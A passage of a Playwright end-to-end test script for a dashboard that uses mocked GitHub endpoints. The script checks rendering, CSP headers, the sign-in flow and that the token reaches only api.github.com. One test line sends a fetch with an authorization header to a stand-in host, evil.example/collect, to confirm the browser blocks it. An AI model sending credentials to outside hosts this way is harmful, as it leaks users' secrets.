/**
 * Runs the built dashboard in a real browser against a stand-in for GitHub's API.
 *
 *   npm run build && node e2e/check-site.mjs [--shots dir]
 *
 * Needs Playwright (resolved from PLAYWRIGHT_PATH, or the usual module path) and
 * its Chromium. It is not part of `npm test` because of that; the unit tests
 * cover the logic and this covers what only a browser shows: that every page
 * renders on an empty factory, that sign-in reports a missing permission in
 * words, and that the token never leaves for any host but GitHub's API.
 */
import { createServer } from "node:http";
import { readFile, mkdir } from "node:fs/promises";
import { existsSync, readFileSync } from "node:fs";
import { createRequire } from "node:module";
import { join, extname, dirname } from "node:path";
import { createHash } from "node:crypto";
import { fileURLToPath } from "node:url";

const require = createRequire(import.meta.url);
const { chromium } = require(process.env.PLAYWRIGHT_PATH ?? "playwright");
const here = dirname(fileURLToPath(import.meta.url));
const OUT = join(here, "..", "out");
const shotsDir = process.argv.includes("--shots") ? process.argv[process.argv.indexOf("--shots") + 1] : null;

const PAGES = ["/", "/env/", "/requests/", "/request/?id=wi-0143", "/request/?id=wi-0146&tab=pr", "/request/?id=wi-0145", "/runs/", "/runs/?id=run-0028", "/guardrails/", "/spend/", "/factory/"];
/** Addresses from the old dashboard, which must still land on a page. */
const MOVED = { "/dashboard/": "/spend/", "/live/": "/", "/work/": "/requests/", "/improvement/": "/guardrails/", "/sessions/": "/guardrails/" };
const TYPES = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".json": "application/json", ".svg": "image/svg+xml", ".woff2": "font/woff2" };

/** The headers file, as Cloudflare Pages applies it: the rules under `/*` go on every response. */
function headerRules() {
  const file = join(OUT, "_headers");
  if (!existsSync(file)) return {};
  const rules = {};
  let applies = false;
  for (const line of readFileSync(file, "utf8").split("\n")) {
    if (line.trim() === "" || line.trim().startsWith("#")) continue;
    if (!line.startsWith(" ")) { applies = line.trim() === "/*"; continue; }
    if (!applies) continue;
    const i = line.indexOf(":");
    rules[line.slice(0, i).trim()] = line.slice(i + 1).trim();
  }
  return rules;
}

/* A static file server that behaves like Cloudflare Pages: a folder serves its index, a miss serves 404.html. */
function serve() {
  const extra = headerRules();
  const server = createServer(async (req, res) => {
    const url = new URL(req.url, "http://x");
    let path = decodeURIComponent(url.pathname);
    let file = join(OUT, path);
    if (path.endsWith("/")) file = join(file, "index.html");
    else if (!extname(file) && existsSync(join(file, "index.html"))) file = join(file, "index.html");
    if (!existsSync(file)) {
      res.writeHead(404, { "content-type": "text/html", ...extra });
      res.end(existsSync(join(OUT, "404.html")) ? await readFile(join(OUT, "404.html")) : "not found");
      return;
    }
    res.writeHead(200, { "content-type": TYPES[extname(file)] ?? "application/octet-stream", ...extra });
    res.end(await readFile(file));
  });
  return new Promise((resolve) => server.listen(0, "127.0.0.1", () => resolve({ server, base: `http://127.0.0.1:${server.address().port}` })));
}

const json = (route, body, status = 200) => route.fulfill({ status, contentType: "application/json", body: JSON.stringify(body) });

/** An empty factory: the repository exists and the token is good, but nothing has ever run. */
function emptyFactory(overrides = {}, { installed = false } = {}) {
  return (route, url) => {
    const p = url.pathname.replace(/^\/repos\/acme\/widgets\/?/, "");
    for (const [key, status] of Object.entries(overrides)) if (p.includes(key)) return json(route, { message: "Resource not accessible by personal access token" }, status);
    if (p === "") return json(route, { permissions: { push: true, admin: true }, default_branch: "main", private: true });
    if (p === "contents") return json(route, []);
    if (p.startsWith("pulls") || p.startsWith("issues")) return json(route, []);
    if (p.startsWith("actions/workflows")) return json(route, { total_count: 0, workflows: [] });
    if (p.includes("check-runs")) return json(route, { total_count: 0, check_runs: [] });
    if (p.startsWith("git/matching-refs")) return json(route, []);
    if (p === "collaborators" || p.startsWith("collaborators")) return json(route, [{ login: "me", role_name: "admin", permissions: { admin: true, push: true } }]);
    if (installed && p.startsWith("contents/.factory/definition/factory.yaml")) {
      return json(route, { content: Buffer.from("schema: factory/1\nbudget:\n  monthly_usd: 35\n").toString("base64"), encoding: "base64", sha: "a".repeat(40) });
    }
    return json(route, { message: "Not Found" }, 404);
  };
}

const problems = [];
const fail = (m) => { problems.push(m); console.log("  FAIL", m); };
const ok = (m) => console.log("  ok  ", m);
const check = (cond, m) => (cond ? ok(m) : fail(m));

const BAD_TEXT = [/\bundefined\b/, /\bNaN\b/, /\[object /, /Something went wrong/i, /GitHub returned/i, /Not found\. Either/i];

async function open(browser, base, handler) {
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 } });
  const page = await context.newPage();
  const seen = { hosts: new Map(), consoleErrors: [], pageErrors: [] };
  page.on("console", (m) => m.type() === "error" && !/fonts\.googleapis\.com|fonts\.gstatic\.com/.test(m.text()) && !/Failed to load resource|ERR_/.test(m.text()) && seen.consoleErrors.push(m.text()));
  page.on("pageerror", (e) => seen.pageErrors.push(String(e)));
  await page.route("**/*", async (route) => {
    const url = new URL(route.request().url());
    if (url.origin === base) return route.continue();
    const headers = route.request().headers();
    seen.hosts.set(url.origin, (seen.hosts.get(url.origin) ?? 0) + 1);
    if (headers["authorization"] !== undefined) seen.hosts.set(url.origin + " WITH TOKEN", 1);
    if (url.origin === "https://api.github.com") return handler(route, url);
    return route.abort(); // fonts and anything else: not needed, and not reachable here
  });
  return { context, page, seen };
}

async function signIn(page, base, token = "github_pat_" + "t".repeat(40), repo = "acme/widgets") {
  // The root is the landing page now: somebody arriving cold is told what this
  // is before being asked to sign in to it. A link carrying a repository — the
  // one setup hands over — skips straight past it, which is what this does.
  await page.goto(`${base}/?repo=${encodeURIComponent(repo)}`);
  await page.getByPlaceholder("owner/name").fill(repo);
  await page.getByPlaceholder("github_pat_…").fill(token);
  await page.getByRole("button", { name: "Connect" }).click();
}


/**
 * The site's own sign-in function and GitHub's sign-in page, stood in for. The
 * static server has no Functions, so /api/auth is answered here, and the
 * redirect to github.com is followed straight back to the dashboard as GitHub
 * would after the person approves.
 */
async function mockSignInService(page, base, { outcome = "approve", refreshStatus = 200 } = {}) {
  const calls = { start: [], exchange: [], refresh: [], config: 0 };
  await page.route(`${base}/api/auth/**`, async (route) => {
    const req = route.request();
    const url = new URL(req.url());
    const path = url.pathname.replace("/api/auth", "");
    if (path === "/config") { calls.config++; return json(route, { enabled: true, install_url: "https://github.com/apps/software-factory-dashboard/installations/new" }); }
    if (path === "/start") {
      calls.start.push({ state: url.searchParams.get("state"), challenge: url.searchParams.get("code_challenge") });
      const authorize = new URL("https://github.com/login/oauth/authorize");
      authorize.searchParams.set("client_id", "Iv1.test");
      authorize.searchParams.set("redirect_uri", `${base}/`);
      authorize.searchParams.set("state", url.searchParams.get("state"));
      authorize.searchParams.set("code_challenge", url.searchParams.get("code_challenge"));
      authorize.searchParams.set("code_challenge_method", "S256");
      return json(route, { authorize_url: authorize.toString() });
    }
    if (path === "/exchange") {
      calls.exchange.push({ body: JSON.parse(req.postData() ?? "{}"), origin: req.headers()["origin"] });
      return json(route, { access_token: "ghu_" + "a".repeat(30), expires_in: 28800, refresh_token: "ghr_" + "b".repeat(30), refresh_token_expires_in: 15897600 });
    }
    if (path === "/refresh") {
      calls.refresh.push(JSON.parse(req.postData() ?? "{}"));
      if (refreshStatus !== 200) return json(route, { error: "bad_refresh_token" }, refreshStatus);
      return json(route, { access_token: "ghu_" + "n".repeat(30), expires_in: 28800, refresh_token: "ghr_" + "m".repeat(30) });
    }
    return json(route, { error: "not found" }, 404);
  });
  await page.route("https://github.com/login/oauth/authorize*", (route) => {
    const u = new URL(route.request().url());
    const back = new URL(`${base}/`);
    back.searchParams.set("state", u.searchParams.get("state"));
    if (outcome === "approve") back.searchParams.set("code", "testcode12345"); else back.searchParams.set("error", "access_denied");
    return route.fulfill({ status: 302, headers: { location: back.toString() } });
  });
  return calls;
}

async function visitAll(page, base, label, { expectEmpty = false } = {}) {
  for (const path of PAGES) {
    await page.goto(base + path);
    await page.locator("main").first().waitFor();
    await page.waitForTimeout(500);
    const text = await page.locator("main").innerText();
    for (const re of BAD_TEXT) if (re.test(text)) fail(`${label} ${path}: shows "${text.match(re)[0]}"`);
    check(text.trim().length > 40, `${label} ${path}: has content (${text.trim().length} chars)`);
    if (expectEmpty) console.log(`     --- ${path}\n${text.split("\n").filter(Boolean).slice(0, 14).map((l) => "     | " + l).join("\n")}`);
    if (shotsDir !== null) {
      await mkdir(shotsDir, { recursive: true });
      await page.screenshot({ path: join(shotsDir, `${label}-${path === "/" ? "home" : path.replace(/[/?=&]+/g, "-").replace(/^-|-$/g, "")}.png`), fullPage: true });
    }
  }
}

const { server, base } = await serve();
const browser = await chromium.launch();
try {
  console.log("1. Sign-in page");
  {
    const { page, context } = await open(browser, base, emptyFactory());
    await page.goto(`${base}/?repo=acme/widgets`);
    await page.getByText("Connect your repository").waitFor();
    check((await page.getByPlaceholder("owner/name").inputValue()) === "acme/widgets", "a link's ?repo= fills the repository");
    const href = await page.getByRole("link", { name: /token form/ }).getAttribute("href");
    const u = new URL(href);
    check(u.origin === "https://github.com" && u.pathname === "/settings/personal-access-tokens/new", "the token link opens GitHub's own form");
    check(u.searchParams.get("target_name") === "acme" && u.searchParams.get("pull_requests") === "write", "the link has the owner and permissions filled in");
    check(/Only select repositories/.test(await page.locator("body").innerText()), "the page says to pick the repository");
    await context.close();
  }

  console.log("1b. The security headers");
  {
    const r = await fetch(`${base}/`);
    const csp = r.headers.get("content-security-policy") ?? "";
    check(/connect-src 'self' https:\/\/api\.github\.com(;|$)/.test(csp), "the page may connect only to itself and api.github.com");
    check(/frame-ancestors 'none'/.test(csp), "it cannot be framed");
    check(r.headers.get("referrer-policy") === "no-referrer", "it sends no referrer");
  }

  console.log("1b. The landing page");
  {
    const { page, context } = await open(browser, base, () => { throw new Error("the landing must not call GitHub"); });
    // A stranger sent the bare link is told what this is before being asked
    // to sign in to it.
    await page.goto(`${base}/`);
    await page.getByRole("heading", { name: /Set up your automated software factory/ }).waitFor();
    ok("a stranger gets the landing page, not a sign-in form");
    check((await page.getByPlaceholder("owner/name").count()) === 0, "the landing does not demand a repository up front");

      // "Set it up" puts the install command in front of the visitor, ready to
      // copy, rather than sending them to a code host to find it.
      await context.grantPermissions(["clipboard-read", "clipboard-write"], { origin: base });
      await page.getByRole("button", { name: "Set it up" }).first().click();
      const dialog = page.getByRole("dialog", { name: /Set up your software factory/ });
      await dialog.waitFor();
      const command = "npx skills add ChampPhil/build-software-factory -g";
      check((await dialog.getByText(command, { exact: true }).count()) === 1, "Set it up shows the install command");
      await dialog.getByRole("button", { name: "Copy", exact: true }).first().click();
      await dialog.getByRole("button", { name: "Copied", exact: true }).waitFor();
      check((await page.evaluate(() => navigator.clipboard.readText())) === command, "the copy button puts exactly the command on the clipboard");
      if (shotsDir !== null) {
        await mkdir(shotsDir, { recursive: true });
        await page.screenshot({ path: join(shotsDir, "landing-install-dialog.png") });
      }
      await page.keyboard.press("Escape");
      await dialog.waitFor({ state: "detached" });
      ok("Escape closes it");
      await page.getByRole("button", { name: "Set it up" }).last().click();
      await dialog.waitFor();
      ok("the closing Set it up opens it too");
      await page.keyboard.press("Escape");

      // The link setup hands over names a repository, and skips it.
    await page.goto(`${base}/?repo=acme%2Fwidgets`);
    await page.getByPlaceholder("owner/name").waitFor();
    ok("a link carrying a repository goes straight to sign-in");
    await context.close();
  }

  console.log("2. Demo");
  {
    const { page, context, seen } = await open(browser, base, () => { throw new Error("demo must not call GitHub"); });
    await page.goto(`${base}/`);
    await page.getByRole("button", { name: /demo/ }).click();
    await page.getByText(/This is a demo/).waitFor();
    await visitAll(page, base, "demo");
    await page.goto(`${base}/request/?id=wi-0143`);
    await page.locator(".said-f.writing .trail-read li").first().waitFor();
    ok("a message being written shows what the factory is reading");
    check(await page.locator(".presence.live").count() === 1, "and the presence line says something is happening");
    await page.getByRole("region", { name: /version 2/ }).waitFor({ timeout: 30000 });
    await page.getByText("$0.06 of $1.00").waitFor({ timeout: 10000 }).catch(() => undefined);
    const talk = await page.locator("main").innerText();
    check(/Done when/.test(talk) && /You decided/.test(talk) && /Not part of this/.test(talk) && /Version 1, replaced/.test(talk), "the summary card lays out the goal, decisions and what is left out, with the old version folded");
    check(!/\*\*|bsf:|▍/.test(talk), "with no Markdown or markers showing");
    // A card must not be wider than its words: a message or plan card half empty on the right looks like squeezed text.
    const squeezed = await page.evaluate(() => [...document.querySelectorAll(".said-p, .plan")].filter((card) => {
      const cs = getComputedStyle(card);
      const inner = card.getBoundingClientRect().width - parseFloat(cs.paddingLeft) - parseFloat(cs.paddingRight);
      return [...card.querySelectorAll(".words p, .plan-build, .plan-goal p")].some((t) => t.getBoundingClientRect().height > 60 && t.getBoundingClientRect().width < inner * 0.8);
    }).length);
    check(squeezed === 0, "message and plan cards are no wider than their text");
    check(/Looked at 3 things/.test(talk) && /\$0\.06 of \$1\.00/.test(talk), "a finished message folds its trail, and the spend is shown against the allowance");
    await page.getByRole("button", { name: "Something’s off" }).click();
    check(await page.evaluate(() => document.activeElement?.getAttribute("aria-label")) === "Your reply", "disagreeing goes straight to the reply box");
    await page.getByRole("button", { name: "Agree and build it" }).click();
    await page.getByText("nothing is saved").first().waitFor();
    ok("agreeing in the demo is refused in words");
    await page.goto(`${base}/guardrails/`);
    await page.getByText("Checked on every change").first().waitFor({ timeout: 10000 });
    const guards = await page.locator("main").innerText();
    check(/Waiting for you/.test(guards) && (await page.getByRole("button", { name: "Turn it on" }).count()) === 2, "the Guardrails page lists the two proposed guardrails with a way to turn each on");
    check(/Checked on every change/.test(guards) && /Proven by a checker/.test(guards) && /Checked by using the app/.test(guards) && /Rules the code must live by/.test(guards), "and shows the four kinds by what they do");
    check(/old cases? left/.test(guards) && /2 of 3 files were checked against today.s list/.test(guards), "with the old cases left and the last check of the codebase");
    check(!/guardrails\.yaml|kind: |baselines/.test(guards), "and no internal names");
    for (const [from, to] of Object.entries(MOVED)) {
      await page.goto(base + from);
      await page.waitForURL((u) => u.pathname === to, { timeout: 5000 }).catch(() => {});
      check(new URL(page.url()).pathname === to, `the old ${from} moves to ${to}`);
    }
    {
      // Proof cards are one per row, as wide as the text, and a promise nobody could check is amber, not the red of a failure.
      await page.goto(`${base}/request/?id=wi-0146&tab=pr`);
      await page.locator(".proof-thumb").first().waitFor({ timeout: 30000 });
      const cards = await page.evaluate(() => [...document.querySelectorAll(".proof-thumb")].map((c) => c.getBoundingClientRect().width / c.closest(".evidence").getBoundingClientRect().width));
      check(cards.length >= 3 && cards.every((w) => w > 0.97), "proof cards are as wide as the text above them");
      const tall = await page.evaluate(() => [...document.querySelectorAll(".proof-thumb.image")].every((c) => c.getBoundingClientRect().height >= 250));
      check(tall, "and a picture card is tall enough to see");
      const colour = (v) => page.evaluate((name) => { const s = document.createElement("i"); s.style.color = `var(${name})`; document.body.append(s); const c = getComputedStyle(s).color; s.remove(); return c; }, v);
      const stop = await colour("--stop");
      const mark = await page.evaluate(() => { const c = document.querySelector('.pr-rows li[data-kind="unchecked"] circle'); return c === null ? null : getComputedStyle(c).fill; });
      check(mark !== null && mark !== stop, "a promise nobody could check is not drawn in the red of a failure");
      const heading = await page.evaluate(() => { const h = document.querySelector(".pr-promised h3.unchecked-h"); return h === null ? null : getComputedStyle(h).color; });
      check(heading !== null && heading !== stop, "and its Not checked heading is not red either");
      // Each unchecked promise says why in plain words: a limit, a try that was blocked, a choice not to try, or nothing.
      const reasons = await page.evaluate(() => [...document.querySelectorAll('.pr-rows li[data-kind="unchecked"] .row-reason')].map((e) => e.textContent));
      for (const word of ["Tried, but blocked", "Can't be checked here", "Not tried", "No reason given"]) check(reasons.includes(word), `an unchecked promise says "${word}"`);
      const untried = await page.evaluate(() => { const e = document.querySelector('.row-reason[data-reason="not_tried"]'); return e === null ? null : getComputedStyle(e).color; });
      check(untried !== null && untried !== stop, "and \"Not tried\" is amber-marked, never red");
    }
    {
      // The acceptance judge on the pull request page: a no, with the picture beside each problem and the next step; a run in progress; and the reason a change is parked.
      const colour = (v) => page.evaluate((name) => { const s = document.createElement("i"); s.style.color = `var(${name})`; document.body.append(s); const c = getComputedStyle(s).color; s.remove(); return c; }, v);
      await page.goto(`${base}/request/?id=wi-0150&tab=pr`);
      await page.locator('[data-judge="no"]').waitFor({ timeout: 30000 });
      const no = await page.locator('[data-judge="no"]').innerText();
      check(/The acceptance judge said no\./.test(no) && /3 problems/.test(no), "when the judge says no, the page says the judge did, and how many problems");
      check(!/verifier rejected/i.test(no), "and does not put it down to the verifier");
      check(/15 pixels short of the right edge/.test(no) && /half built/.test(no) && /labels do not line up/.test(no), "each problem is written out in plain words");
      await page.locator('[data-judge="no"] .judge-shot').first().waitFor({ timeout: 30000 });
      const problems = await page.evaluate(() => [...document.querySelectorAll('[data-judge="no"] .judge-problem')].map((p) => p.querySelector("img") !== null));
      check(problems.length === 3 && problems.every(Boolean), "every problem has the picture it was seen in beside it");
      check(/What happens next\. The builder is fixing what was found\. This is attempt 2 of 3\./.test(no), "and it says what happens next, from what the factory recorded");
      const bg = await page.evaluate(() => getComputedStyle(document.querySelector('[data-judge="no"]')).backgroundColor);
      check(bg !== (await colour("--stop-wash")), "a no from the judge is amber, not the red of something broken");
      check((await page.locator('.waiting-note.acting').count()) === 1 && /The factory is working on this/.test(await page.locator('.waiting-note.acting').innerText()), "the factory's own work is shown above, with what it is doing and what ends it");
      check(/handing|fixing/.test(await page.locator(".mergebar .what").innerText()), "and the draft bar says why the factory has not finished");

      await page.goto(`${base}/request/?id=wi-0151&tab=pr`);
      await page.locator('[data-judge="working"]').waitFor({ timeout: 30000 });
      const working = await page.locator('[data-judge="working"]').innerText();
      check(/The acceptance judge is working\. It has run for \d+/.test(working), "while the judge runs, the page says so, with how long it has run");
      check(/looking at 2 things/.test(working) && /The settings page/.test(working) && /The sign-out message/.test(working), "and lists what it will look at");
      check((await page.locator('[data-judge="working"] li[data-state="waiting"]').count()) === 2 && !/accept it/.test(working), "with no answer made up before it arrives");
      const first = /run for (\d+)/.exec(working)?.[1];
      await page.waitForTimeout(2500);
      const later = /run for (\d+)/.exec(await page.locator('[data-judge="working"]').innerText())?.[1];
      check(first !== undefined && later !== undefined && Number(later) >= Number(first), "and the time it has run keeps counting");

      await page.goto(`${base}/request/?id=wi-0152&tab=pr`);
      await page.locator('.waiting-note[data-waiting="wait_sandbox"]').waitFor({ timeout: 30000 });
      const parked = await page.locator('.waiting-note[data-waiting="wait_sandbox"]').innerText();
      check(/Waiting for/.test(parked) && /It ends when/.test(parked) && /Since/.test(parked), "a parked change says what it waits for, what ends the wait and since when");
      check(/sandbox/.test(parked) && !/Draft: the factory hasn.t finished with this\.$/.test(await page.locator(".mergebar .what").innerText()), "and the draft bar no longer says only that the factory has not finished");
      const edge = await page.evaluate(() => getComputedStyle(document.querySelector(".waiting-note")).boxShadow);
      check(edge.includes(await colour("--care")) && !edge.includes(await colour("--stop")), "and waiting is amber, never the red of something broken");
      check((await page.locator('[data-judge]').count()) === 0, "a change the judge never looked at shows no judge card");
    }
    await page.goto(`${base}/?demo`).catch(() => {});
    check(![...seen.hosts.keys()].some((h) => h.includes("api.github.com")), "the demo makes no request to GitHub");
    check(seen.pageErrors.length === 0 && seen.consoleErrors.length === 0, `demo: no browser errors ${[...seen.pageErrors, ...seen.consoleErrors].join(" | ")}`);
    // a write is refused in words
    await page.goto(`${base}/factory/`);
    await context.close();
  }

  console.log("3. Empty factory");
  {
    const { page, context, seen } = await open(browser, base, emptyFactory());
    await signIn(page, base);
    await page.getByText("Waiting on you").first().waitFor();
    await visitAll(page, base, "empty", { expectEmpty: true });
    check(seen.pageErrors.length === 0 && seen.consoleErrors.length === 0, `empty: no browser errors ${[...seen.pageErrors, ...seen.consoleErrors].join(" | ")}`);
    const home = await (async () => {
      await page.goto(`${base}/`);
      // Wait for the words rather than a fixed time: on a slow machine 600 ms read a page still loading.
      await page.getByText(/no factory on this repository yet/i).first().waitFor({ timeout: 10000 }).catch(() => undefined);
      return page.locator("main").innerText();
    })();
    check(/no factory on this repository yet/i.test(home) && /Claude Code/.test(home), "a repository with no factory is told how to get one");
    const verdict = await page.evaluate(() => fetch("https://evil.example/collect", { headers: { authorization: "x" } }).then(() => "sent", () => "blocked"));
    check(verdict === "blocked" && ![...seen.hosts.keys()].some((h) => h.includes("evil.example")), "the browser itself blocks a request to any other host");
    const tokenHosts = [...seen.hosts.keys()].filter((h) => h.endsWith("WITH TOKEN"));
    check(tokenHosts.length === 1 && tokenHosts[0] === "https://api.github.com WITH TOKEN", `the token went only to api.github.com (${tokenHosts.join(", ")})`);
    await context.close();
  }

  console.log("3b. A factory that is set up and has not run");
  {
    const { page, context } = await open(browser, base, emptyFactory({}, { installed: true }));
    await signIn(page, base);
    await page.getByText("Waiting on you").first().waitFor();
    await page.waitForTimeout(800);
    const home = await page.locator("main").innerText();
    check(/set up here and has not run yet/i.test(home), "a set-up factory with no runs is told what starts the first");
    check(!/no factory on this repository/i.test(home), "and is not told it has no factory");
    await context.close();
  }

  console.log("3c. Sending a request caps the title at 80 chars, jumps straight into Conversation with Turn 1, and updates Home + Runs");
  {
    let createdIssue = null;
    const baseHandler = emptyFactory({}, { installed: true });
    const { page, context, seen } = await open(browser, base, (route, url) => {
      const p = url.pathname.replace(/^\/repos\/acme\/widgets\/?/, "");
      const method = route.request().method();
      if (method === "POST" && p === "issues") {
        const body = JSON.parse(route.request().postData() ?? "{}");
        createdIssue = {
          number: 71,
          title: body.title,
          body: body.body,
          html_url: "https://github.com/acme/widgets/issues/71",
          created_at: new Date().toISOString(),
          user: { login: "me" },
          labels: (body.labels ?? []).map((name) => ({ name })),
          author_association: "OWNER",
        };
        return json(route, createdIssue, 201);
      }
      if (method === "GET" && p === "issues" && createdIssue !== null) return json(route, [createdIssue]);
      if (method === "GET" && p === "issues/71" && createdIssue !== null) return json(route, createdIssue);
      if (method === "GET" && p === "issues/71/comments") return json(route, []);
      return baseHandler(route, url);
    });
    await signIn(page, base);
    await page.getByText("Waiting on you").first().waitFor();
    const titleInput = page.locator("#nr-title");
    await titleInput.fill("X".repeat(110));
    const cappedVal = await titleInput.inputValue();
    check(cappedVal.length === 80, `title input caps at 80 chars (got ${cappedVal.length})`);
    await titleInput.fill("Add an annual pricing toggle");
    await page.locator("#nr-body").fill("Show Monthly and Annual side-by-side above the three plan cards, with 20% annual savings.");
    await page.locator("#nr-goal").fill("Clicking Annual updates all three plan prices");
    await page.getByRole("button", { name: "Send to the factory" }).click();
    await page.waitForURL((u) => u.pathname === "/request/" && u.searchParams.get("issue") === "71", { timeout: 5000 });
    await page.getByText(/Add an annual pricing toggle/).first().waitFor();
    const talkText = await page.locator("main").innerText();
    check(
      /Feature/.test(talkText) &&
        /Show Monthly and Annual side-by-side/.test(talkText) &&
        /Clicking Annual updates all three plan prices/.test(talkText) &&
        !/\*\*/.test(talkText),
      "immediately opens the conversation with the full structured opening turn and no raw Markdown",
    );
    await page.goto(`${base}/`);
    await page.getByText("Happening now").waitFor();
    const homeAfter = await page.locator("main").innerText();
    check(/One run is going\./.test(homeAfter) && /Add an annual pricing toggle/.test(homeAfter), "Home shows One run is going and lists the new request under Happening now + Going now");
    await page.goto(`${base}/runs/`);
    await page.getByText("Add an annual pricing toggle").waitFor();
    const runsAfter = await page.locator("main").innerText();
    check(/Picking this up/.test(runsAfter), "Runs page immediately shows the starting request before any PR exists");
    check(seen.pageErrors.length === 0 && seen.consoleErrors.length === 0, `send-flow: no browser errors ${[...seen.pageErrors, ...seen.consoleErrors].join(" | ")}`);
    await context.close();
  }

  console.log("3d. The state the audit found: stale live files, a failed draft pull request, Markdown in the factory's words");
  {
    const now = Date.now();
    const iso = (msAgo) => new Date(now - msAgo).toISOString();
    const H = 3_600_000;
    const put = (obj) => ({ content: Buffer.from(JSON.stringify(obj)).toString("base64"), encoding: "base64", sha: "b".repeat(40) });
    const files = {
      "ledger.json": {
        schema: "ledger/1", updated_at: iso(60_000), merge_queue: [], recent: [],
        open: [
          { work_item: "wi-72", pipeline: "product_work", request_kind: "feature", status: "in_review", pr: 72, source_ref: "#72", created_at: iso(30 * H) },
          { work_item: "wi-old", pipeline: "product_work", request_kind: "feature", status: "running", pr: null, source_ref: "#70", created_at: iso(9 * H) },
        ],
      },
      "index.json": {
        schema: "index/1", updated_at: iso(60_000), factory: { runner: "0.3.0", harness: "claude-code" },
        metrics: { window_days: 30, runs: 1, merged: 1, automation_rate: 1, spend_usd: 4.2 },
        recent_runs: ["run-fin"],
      },
      "runs/run-fin.json": { schema: "run/1", id: "run-fin", work_item: "wi-72", pipeline: "product_work", actor: { kind: "agent", harness: "claude-code" }, started_at: iso(29 * H), ended_at: iso(29 * H - 1000), duration_sec: 1978, outcome: "draft_pr", pr: 72, cost_usd: 6.208, gates: [],
        // The shape a real run was written in: a real cost, and "unknown" and zero tokens where nobody measured.
        steps: [
          { role: "triage", model: "unknown", attempt: 1, duration_sec: 353, tokens: { in: 0, out: 0 }, cost_usd: 0.1223, exit: "ok" },
          { role: "spec", model: "unknown", attempt: 1, duration_sec: 623, tokens: { in: 0, out: 0 }, cost_usd: 5.4567, exit: "ok" },
          { role: "builder", model: "unknown", attempt: 1, duration_sec: 696, tokens: { in: 0, out: 0 }, cost_usd: 0.629, exit: "ok" },
        ] },
      "work-items/wi-72.json": { id: "wi-72", created_at: iso(30 * H), pipeline: "product_work", request_kind: "feature", title: "Update the loading screens", body: null, status: "in_review", pr: 72, parent: null, source: { kind: "issue", ref: "#72", actor: "maya" },
        routing: { by: "chief_of_staff", reason: "triage failed: unusable output, no JSON in reply", at: iso(30 * H) } },
      "work-items/wi-old.json": { id: "wi-old", created_at: iso(9 * H), pipeline: "product_work", request_kind: "feature", title: "Add a dark mode toggle", body: null, status: "running", pr: null, parent: null, source: { kind: "issue", ref: "#70", actor: "maya" } },
      "reports/wi-72/verifier.json": { role: "verifier", attempt: 1, media_prefix: "", report: { blocks: [{ type: "file", file: "a.png", caption: "FAIL: the loading screen never appears" }, { type: "file", file: "b.png", caption: "PASS: the page still opens" }] } },
      // Two live files nobody deleted: one for a run that finished, one for a request that died 9 hours ago.
      "live/run-fin.json": { schema: "live/1", run: "run-fin", work_item: "wi-72", pipeline: "product_work", step: "verifier", started_at: iso(29 * H) },
      "live/run-old.json": { schema: "live/1", run: "run-old", work_item: "wi-old", pipeline: "product_work", step: "builder", started_at: iso(9 * H) },
    };
    const pr72 = { number: 72, title: "Update the loading screens", draft: true, state: "open", merged: false, html_url: "https://github.com/acme/widgets/pull/72", created_at: iso(29 * H), updated_at: iso(29 * H), user: { login: "factory[bot]", type: "Bot" }, labels: [{ name: "factory:product-work" }], head: { ref: "factory/wi-72", sha: "c".repeat(40) }, base: { ref: "main" }, body: "## Summary\n\n> **Adds** the loading screens\n\n- `Spinner` component", additions: 4, deletions: 1, changed_files: 1, mergeable_state: "clean" };
    const handler = (route, url) => {
      const p = url.pathname.replace(/^\/repos\/acme\/widgets\/?/, "");
      if (p === "") return json(route, { permissions: { push: true, admin: true }, default_branch: "main", private: true });
      if (p === "contents/.factory/definition/factory.yaml") return json(route, { content: Buffer.from("schema: factory/1\nbudget:\n  monthly_usd: 35\n").toString("base64"), encoding: "base64", sha: "a".repeat(40) });
      if (p === "contents/live") return json(route, ["run-fin", "run-old"].map((n) => ({ name: `${n}.json`, type: "file" })));
      if (p.startsWith("contents/")) {
        const file = decodeURIComponent(p.slice("contents/".length));
        return files[file] === undefined ? json(route, { message: "Not Found" }, 404) : json(route, put(files[file]));
      }
      if (p === "pulls/72") return json(route, pr72);
      if (p === "pulls/72/files") return json(route, []);
      if (p === "pulls") return json(route, [pr72]);
      if (p.startsWith("pulls") || p.startsWith("issues")) return json(route, []);
      if (p.startsWith("actions/workflows")) return json(route, { total_count: 0, workflows: [] });
      if (p.startsWith("actions/runs")) return json(route, { total_count: 0, workflow_runs: [] });
      if (p.includes("check-runs")) return json(route, { total_count: 0, check_runs: [] });
      if (p.startsWith("git/ref/factory/data")) return json(route, { object: { sha: "d".repeat(40) } });
      if (p.startsWith("git/matching-refs")) return json(route, []);
      if (p.startsWith("collaborators")) return json(route, [{ login: "me", role_name: "admin", permissions: { admin: true, push: true } }]);
      return json(route, { message: "Not Found" }, 404);
    };
    const { page, context, seen } = await open(browser, base, handler);
    await signIn(page, base);
    await page.getByText("Waiting on you").first().waitFor();
    await page.getByText(/Stopped responding/).first().waitFor({ timeout: 15000 });
    const home = await page.locator("main").innerText();
    check(/Two things need you\./.test(home), "the Briefing counts what needs a person, from one list");
    check(/Stalled: verification failed/.test(home) && /the loading screen never appears/.test(home), "a draft the verifier failed is a card that says what failed");
    check(/Stopped responding/.test(home) && /Add a dark mode toggle/.test(home), "a run with no news for 9 hours is a card, not a spinner");
    check(/Nothing is running\./.test(home), "no stale live file is counted as running");
    check((await page.locator(".live-run, .run-line, .wi-card").count()) === 0, "and none is drawn as a running row");
    check(!/Nothing needs you/.test(home), "and the page does not claim nothing needs you");

    const tabCount = async () => (await page.getByRole("tab", { name: /Needs you/ }).innerText()).replace(/\s+/g, " ");
    await page.goto(`${base}/requests/`);
    await page.getByRole("tab", { name: /Needs you/ }).waitFor();
    await page.waitForFunction(() => /Needs you\s*2/.test(document.body.innerText), null, { timeout: 15000 }).catch(() => {});
    check(/Needs you 2/.test(await tabCount()), "Requests shows the same count for Needs you");
    const inProgress = (await page.getByRole("tab", { name: /In progress/ }).innerText()).replace(/\s+/g, " ");
    check(/In progress 0/.test(inProgress), "and nothing under In progress");

    const looksRaw = (text) => /(^|\n)\s*#{1,4}\s|\*\*|`|(^|\n)\s*>\s/.test(text);
    const auditPages = ["/", "/requests/", "/request/?id=wi-72&tab=pr", "/request/?id=wi-72&tab=activity", "/request/?id=wi-old", "/runs/", "/runs/?id=run-fin", "/spend/", "/factory/", "/guardrails/"];
    for (const path of auditPages) {
      await page.goto(base + path);
      await page.locator("main").first().waitFor();
